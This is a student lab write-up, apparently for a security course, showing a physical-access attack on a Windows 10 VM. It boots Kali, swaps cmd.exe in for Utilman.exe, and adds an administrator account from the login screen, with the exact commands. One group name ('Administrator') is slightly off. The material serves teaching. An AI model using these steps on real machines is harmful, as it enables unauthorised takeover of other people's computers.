# Physical Access
### Windows Virtual Machine Creation
Once you download the Windows 10 VM, you'll need to set it up.
1. In VMware, go to File -> Open and click on the Windows VM image
2. Once it's uploaded, open the CD/DVD settings in the VM and import the Kali download
3. Make sure you check off the "Connect at Power On" setting

Now that it's set up, you're going to need to enter the BIOS so it can launch Kali.
1. Start up your machine and mash f2 until the BIOS opens
2. Go to the "Boot" section and hit + on "CD-ROM Drive" until it's at the top of the list
3. Press f10 to save and exit
4. Launch Kali via "Live System"

Now, your Windows machine should start up on Kali.

![image](https://github.com/tkdkel/SEC-335-01/assets/71239751/92508cff-03c8-43db-81b5-10e82bcb9cfd)

### Changing Things with Physical Access
1. List your disks on the Kali machine: `lsblk`

The Windows partition will be the 60 gb one. In my case, it was sda2. Now you need to mount it.
1. Create a directory to mount the partition on: `mkdir mountpoint`
2. Mount the partition: `sudo mount /dev/sda2 mountpoint`

Once you've mounted it, you need to get to System32 and change the names of Utilman.exe and cmd.exe.
1. Go to System32: `cd mountpoint/Windows/System32`
2. Change Utilman.exe to a different name: `cp Utilman.exe Utilman2.exe`
3. Change cmd to Utilman: ` cp cmd.exe Utilman.exe`

Now shut down your machine and boot up in the Windows machine. You can open up cmd by hitting ctrl+u. Now add an administrator user.
1. Create a user: `net user Kali password /add`
2. Make them an administrator: `net localgroup Administrator Kali /add`

You should also make sure you go back and revert cmd and Utilman to their original state.

# Reflection

Overall this assignment was fairly simple. I originally had issues mounting everything because I mounted the wrong partition and had to revert everything. Past that, it wasn't too difficult aside from struggling with my laptop that has a fried GPU. It was interesting seeing that this is something that can work, as I wasn't aware of this. 
